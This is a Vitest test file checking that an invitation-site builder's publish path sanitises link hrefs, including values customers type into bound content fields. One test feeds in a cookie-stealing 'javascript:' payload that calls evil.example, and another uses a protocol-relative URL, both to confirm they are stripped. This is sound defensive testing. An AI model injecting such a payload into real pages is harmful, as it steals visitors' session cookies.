import { describe, expect, it } from "vitest";
import { PluginLink } from "../plugins/Link";
import { renderProjectData } from "./render-project-data";

/**
 * A bound `href`, through the **real** publish path.
 *
 * ## Why this file exists rather than only the plugin's own suite
 *
 * `plugins/Link/link-plugin.test.ts` runs in jsdom, because the wrap branch reads
 * computed style. That leaves the half that actually matters for safety untested
 * where it actually runs: `renderProjectData` is what `/i`, `/t` and both previews
 * call, it is **headless**, and it applies only the plugins that opted into the
 * environment. Three things can only be asserted here:
 *
 * 1. **The sanitiser reaches a published page at all.** It lives in the `link`
 *    type's `getAttrToHTML`, so it exists only if `PluginLink` is in the render
 *    plugin list with `production` among its `environments`. Drop either and every
 *    page emits its raw `href` — including `javascript:` — and *nothing fails*.
 *    See `docs/RISKS.md {#href-allowlist}`.
 * 2. **A resolver resolves before it is checked**, so the allowlist sees the URL a
 *    guest would actually follow rather than the resolver object.
 * 3. **A customer cannot inject a scheme through a content field**, which is the
 *    one path that never passes a designer's eyes ([ADR 0032]).
 */

/**
 * No `dataSources` here on purpose: `renderProjectData` merges the reserved
 * `content` source itself from `contentValues`, and that merge **replaces** the
 * record — a designer's seeded sample value is not what a guest sees. So every
 * case below supplies the customer's answer the way the public routes do.
 */
const project = (attributes: Record<string, unknown>) => ({
  pages: [
    {
      frames: [
        {
          component: {
            type: "wrapper",
            components: [
              {
                type: "link",
                attributes,
                // A definition object, never `components: "…"` — a string goes
                // through `DOMParser`, which headless does not have. [ADR 0007],
                // and this file is on the very path that guard exists for.
                components: [
                  { type: "textnode", content: "Konfirmasi kehadiran" },
                ],
              },
            ],
          },
        },
      ],
    },
  ],
});

const render = (attributes: Record<string, unknown>, values?: Record<string, unknown>) =>
  renderProjectData(project(attributes) as never, {
    plugins: [PluginLink],
    env: "production",
    contentValues: values ?? null,
  }).html;

const bound = (path: string) => ({
  type: "data-variable",
  path,
  defaultValue: "",
});

describe("a published link", () => {
  it("emits a literal href", () => {
    expect(render({ href: "https://undangon.id/rsvp" })).toContain(
      'href="https://undangon.id/rsvp"',
    );
  });

  it("resolves a bound href from the customer's answer", () => {
    const html = render({ href: bound("content.values.rsvpUrl") }, {
      rsvpUrl: "https://forms.example/rsvp",
    });

    expect(html).toContain('href="https://forms.example/rsvp"');
    // Not the resolver, and not its stringification.
    expect(html).not.toContain("data-variable");
    expect(html).not.toContain("object Object");
  });

  it("publishes an inert anchor when the binding resolves to nothing", () => {
    // A field the customer left blank, or one the designer deleted after binding.
    // `safeHref` refuses a non-string and an empty string alike, so the attribute
    // is dropped rather than emitted empty — an `href=""` is a link to the current
    // page, which looks like it works and does not.
    const html = render({ href: bound("content.values.rsvpUrl") });

    expect(html).toContain("<a>");
    expect(html).not.toContain("href");
    expect(html).toContain("Konfirmasi kehadiran");
  });

  it("refuses a javascript: URL a customer typed into the bound field", () => {
    // The path the trait input cannot guard: the value never passes through it.
    const html = render({ href: bound("content.values.rsvpUrl") }, {
      rsvpUrl: "javascript:fetch('//evil.example?c='+document.cookie)",
    });

    expect(html).not.toContain("javascript");
    expect(html).not.toContain("href");
    // The element survives, inert — visible and fixable.
    expect(html).toContain("Konfirmasi kehadiran");
  });

  it("refuses a protocol-relative URL, which silently leaves the site", () => {
    const html = render({ href: bound("content.values.rsvpUrl") }, {
      rsvpUrl: "//evil.example/rsvp",
    });

    expect(html).not.toContain("evil.example");
  });

  it("allows the schemes an invitation actually needs", () => {
    ["mailto:kami@undangon.id", "tel:+628123456789", "#lokasi", "/rsvp"].forEach(
      (href) => {
        expect(render({ href })).toContain(`href="${href}"`);
      },
    );
  });

  it("adds to an authored rel instead of replacing it", () => {
    // `rel` is a space-separated token list; assigning over it threw away a
    // designer's or an import's `nofollow`.
    const html = render({
      href: "https://maps.example/venue",
      target: "_blank",
      rel: "nofollow",
    });

    expect(html).toContain("nofollow");
    expect(html).toContain("noopener");
    expect(html).toContain("noreferrer");
  });

  it("hardens a new-tab link", () => {
    const html = render({
      href: "https://maps.example/venue",
      target: "_blank",
    });

    expect(html).toContain('rel="noopener noreferrer"');
  });
});
